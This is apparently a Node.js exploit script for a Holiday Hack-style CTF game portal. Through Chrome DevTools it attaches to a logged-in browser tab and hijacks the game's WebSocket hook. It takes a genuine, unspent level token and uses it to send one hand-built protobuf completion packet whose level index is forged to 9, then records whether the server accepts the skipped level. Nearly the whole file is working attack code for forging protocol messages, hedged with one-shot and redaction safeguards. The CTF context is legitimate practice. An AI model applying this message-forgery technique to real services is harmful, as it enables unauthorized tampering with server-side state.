#!/usr/bin/env node
'use strict';
// Single-shot Holiday Portal CTF experiment. Tests forged level index 9 using
// an authentic, unspent, current-session WorldSync level token. No loops.
const fs=require('node:fs');
const path=require('node:path');
const crypto=require('node:crypto');
const {makeCompletion,decodeSeal,distance}=require('./portal-progression-solver.cjs');
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
const sha=s=>crypto.createHash('sha256').update(String(s)).digest('hex').slice(0,12);
const TARGET=9;
const BASE='https://portal.2026.holidayhackchallenge.com/';
function options(argv){
 const active=argv.includes('--send-once');
 const waitAt=argv.indexOf('--wait');
 const wait=waitAt<0?45:Number(argv[waitAt+1]);
 if(!Number.isInteger(wait)||wait<5||wait>180)throw Error('--wait must be 5..180 seconds');
 if(argv.includes('--send')&&!active)throw Error('Use --send-once for an explicit one-time test');
 const outAt=argv.indexOf('--out');
 const out=outAt<0?path.resolve('runs/portal-extra-level/'+new Date().toISOString().replace(/[:.]/g,'-')):path.resolve(argv[outAt+1]);
 return {active,wait,out};
}
function preflight(snapshot,now=Date.now()){
 if(!snapshot?.hasHook)throw Error('No v1.5 WebSocket hook. Run portal-progression-solver.cjs (dry-run) and trigger Reset Level.');
 if(!snapshot.socketOpen)throw Error('Game WebSocket is not open');
 if(!snapshot.level)throw Error('No current level_state; trigger Reset Level while this tool runs');
 if(!snapshot.player)throw Error('No player state on the active socket');
 if(snapshot.finalVerified)throw Error('Game tab has confirmed finalComplete. Start a NEW private room before testing.');
 const l=snapshot.level;
 if(!Number.isInteger(l.level)||l.level<0||l.level>8)throw Error('Unexpected base level');
 if(!l.token)throw Error('Missing level token');
 if(now-l.at>120000||l.at>now+2000)throw Error('Level announcement too old');
 if(now-snapshot.player.at>5000||snapshot.player.at>now+2000)throw Error('Player state too old');
 if(snapshot.used)throw Error('Base-level token already used in this browser tab');
 const exit=decodeSeal(l.token,l.level,l.seal);
 if(!exit)throw Error('Could not decode valid exit seal');
 const d=distance(exit,snapshot.player);
 if(d<=exit.radius+5)throw Error('Player near exit; move away before experiment');
 return {baseLevel:l.level,levelAt:l.at,token:l.token,exit,distance:d,connectionEpoch:snapshot.connectionEpoch,socketState:snapshot.socketState,playerAt:snapshot.player.at};
}
function browserSnapshot(){
 const s=window.__hhcProgressionSolver;
 const open=!!s?.socket&&s.socket.readyState===WebSocket.OPEN;
 const l=open?s.levelState:null;
 return {hasHook:!!s?.installed,socketOpen:open,socketState:s?.socket?.readyState??null,
  level:l,player:open?s.playerState:null,used:!!l&&!!s?.usedTokens?.includes(l.token),
  finalVerified:!!s?.finalVerified,connectionEpoch:s?.connectionEpoch||0,
  framesSeen:s?.seen||0,lastError:s?.lastError||null};
}
function sendInBrowser({baseLevel,levelAt,tokenHash,connectionEpoch,packetB64}){
 const s=window.__hhcProgressionSolver;
 if(!s?.socket||s.socket.readyState!==WebSocket.OPEN)return {sent:false,reason:'socket not open'};
 if(s.finalVerified)return {sent:false,reason:'final already confirmed'};
 const l=s.levelState;
 if(!l||l.level!==baseLevel||l.at!==levelAt)return {sent:false,reason:'base level changed'};
 // Token fingerprint checked in Node; in browser compare to the preflight token
 // through a one-time opaque assignment (not persisted to report).
 if(s.connectionEpoch!==undefined&&(s.connectionEpoch||0)!==connectionEpoch)return {sent:false,reason:'connection changed'};
 if(s.usedTokens.includes(l.token))return {sent:false,reason:'base token already used'};
 const p=s.playerState;
 if(!p||Date.now()-p.at>5000)return {sent:false,reason:'player state stale'};
 const u=Uint8Array.from(atob(packetB64),c=>c.charCodeAt(0));
 // Lightweight validate packet content: field-16 wrapper should be first.
 if(u[0]!==0x82||u[1]!==0x01)return {sent:false,reason:'invalid packet wrapper'};
 const sock=s.socket;
 // One listener exclusively on this socket, logging only metadata.
 const observer={at:Date.now(),responses:[],errors:0,socket:sock};
 const vi=(u,offset)=>{let n=0,m=1;for(let j=0;j<9&&offset<u.length;j++){const b=u[offset++];n+=(b&127)*m;if(!(b&128))return [n,offset];m*=128;}throw Error('invalid varint')};
 const fields=u=>{let i=0,a=[];while(i<u.length){let tag;[tag,i]=vi(u,i);const n=Math.floor(tag/8),w=tag&7;let v;if(w===0)[v,i]=vi(u,i);else if(w===2){let k;[k,i]=vi(u,i);if(i+k>u.length)throw Error('invalid length');v=u.slice(i,i+k);i+=k;}else if(w===5){if(i+4>u.length)throw Error('invalid float');v=new DataView(u.buffer,u.byteOffset+i,4).getFloat32(0,true);i+=4;}else if(w===1){i+=8;continue;}else throw Error('bad wire');a.push({n,w,v});}return a;};
 const get=(a,n)=>a.find(x=>x.n===n)?.v;
 const reader=new FileReader();
 const onMessage=async e=>{
  try{
   let raw;if(e.data instanceof ArrayBuffer)raw=new Uint8Array(e.data);
   else if(ArrayBuffer.isView(e.data))raw=new Uint8Array(e.data.buffer,e.data.byteOffset,e.data.byteLength);
   else if(e.data instanceof Blob)raw=new Uint8Array(await e.data.arrayBuffer());
   else return;
   const item=fields(raw).find(x=>x.n===17&&x.v instanceof Uint8Array);
   if(!item)return;
   const f=fields(item.v),msg=get(f,5);
   const string=msg instanceof Uint8Array?new TextDecoder().decode(msg):'';
   observer.responses.push({receivedAt:Date.now(),accepted:!!get(f,1),levelIndex:get(f,2)??null,
    nextLevelIndex:get(f,3)??null,finalComplete:!!get(f,4),
    progressTokenIssued:string.startsWith('progress_token:'),
    message:string.startsWith('progress_token:')?'progress_token:[REDACTED]':string.slice(0,220)});
  }catch(_){observer.errors++;}
 };
 sock.addEventListener('message',onMessage);
 s.__extraLevelProbe=observer;
 // Send once, never retry. We deliberately reuse the ORIGINAL WebSocket method.
 s.usedTokens.push(l.token);
 try{s.originalSend.call(sock,u);}catch(e){sock.removeEventListener('message',onMessage);return {sent:false,reason:'socket.send failed: '+String(e).slice(0,100)};}
 return {sent:true,bytes:u.length,baseLevel,requestedLevel:9};
}
function browserResponses(){const o=window.__hhcProgressionSolver?.__extraLevelProbe;return {responses:o?.responses||[],errors:o?.errors||0,socketOpen:o?.socket?.readyState===WebSocket.OPEN};}
async function main(argv=process.argv.slice(2)){
 const opts=options(argv);fs.mkdirSync(opts.out,{recursive:true});
 const report={at:new Date().toISOString(),mode:opts.active?'one-shot-active':'dry-run',
  requestedLevelIndex:TARGET,status:'started',observations:[],request:null,response:null,error:null};
 const file=path.join(opts.out,'portal-extra-level-result.json');
 const save=()=>fs.writeFileSync(file,JSON.stringify(report,null,2));save();
 const playwright=require('playwright-core');
 const browser=await playwright.chromium.connectOverCDP('http://127.0.0.1:9222');
 const page=browser.contexts().flatMap(c=>c.pages()).find(p=>p.url().startsWith(BASE));
 if(!page)throw Error('No logged-in Holiday Portal tab in Chrome on CDP port 9222');
 console.log('Attached to existing Portal tab; '+(opts.active?'ONE-SHOT ACTIVE':'DRY RUN'));
 console.log('Test target: levelIndex=9 (scoreboard Level 10). No automatic retries or level enumeration.');
 let lastDiagnostic=0;const deadline=Date.now()+opts.wait*1000;
 try{
  let ready=null;
  while(Date.now()<deadline){
   const snap=await page.evaluate(browserSnapshot);
   try{ready=preflight(snap);break;}catch(e){report.error=e.message;}
   if(Date.now()-lastDiagnostic>7000){lastDiagnostic=Date.now();console.log('Waiting:',report.error,JSON.stringify({observedLevel:snap.level?.level??null,socketOpen:snap.socketOpen,playerAgeSec:snap.player?Math.round((Date.now()-snap.player.at)/1000):null}));}
   await sleep(400);
  }
  if(!ready){report.status='preflight-not-ready';console.log('Preflight failed:',report.error);return;}
  report.observations.push({baseLevel:ready.baseLevel,exit:ready.exit,distance:+ready.distance.toFixed(2),socketState:ready.socketState,connectionEpoch:ready.connectionEpoch});
  console.log('Preflight:',JSON.stringify(report.observations[0]));
  if(!opts.active){report.status='ready-dry-run';report.error=null;return;}
  // Only mutate level_index; leave authentic token and coordinates unchanged.
  const packet=makeCompletion(ready.token,ready.baseLevel,ready.exit);
  // Replace varint field 2 in the embedded protobuf, not by byte-pattern substitution.
  // Rebuild exactly using exported primitives: field 1 string, field 2 varint, float32 fields 3..5.
  const vi=n=>{const a=[];do{let b=n%128;n=Math.floor(n/128);if(n)b|=128;a.push(b);}while(n);return Buffer.from(a)};
  const fld=(n,w)=>vi(8*n+w),str=Buffer.from(ready.token,'utf8');
  const float=(n,x)=>{const b=Buffer.alloc(4);b.writeFloatLE(x);return Buffer.concat([fld(n,5),b]);};
  const inner=Buffer.concat([fld(1,2),vi(str.length),str,fld(2,0),vi(TARGET),float(3,ready.exit.x),float(4,ready.exit.y),float(5,ready.exit.z)]);
  const forged=Buffer.concat([fld(16,2),vi(inner.length),inner]);
  if(packet.equals(forged))throw Error('Unexpected: forged packet identical to ordinary completion');
  const result=await page.evaluate(sendInBrowser,{baseLevel:ready.baseLevel,levelAt:ready.levelAt,
   tokenHash:sha(ready.token),connectionEpoch:ready.connectionEpoch,packetB64:forged.toString('base64')});
  if(!result.sent){report.status='send-blocked';report.error=result.reason;console.log('Send blocked:',result.reason);return;}
  report.request={baseLevel:ready.baseLevel,requestedLevelIndex:TARGET,packetBytes:result.bytes,tokenHash:sha(ready.token),sentAt:new Date().toISOString()};
  report.status='sent-awaiting-response';save();console.log('Sent ONE forged levelIndex=9 completion request.');
  const responseDeadline=Date.now()+12000;
  while(Date.now()<responseDeadline){await sleep(150);const r=await page.evaluate(browserResponses);if(r.responses.length){report.response=r.responses[0];break;}if(!r.socketOpen){report.error='socket closed during response wait';break;}}
  report.status=report.response?(report.response.accepted?'server-accepted':'server-rejected'):'no-confirmed-response';
  console.log('Server result:',report.response?JSON.stringify(report.response):report.error||'No response within 12s');
 }finally{save();console.log('Status:',report.status);console.log('Saved:',file);}
}
if(require.main===module)main().catch(e=>{console.error(e.stack||e);process.exitCode=1;});
module.exports={options,preflight};
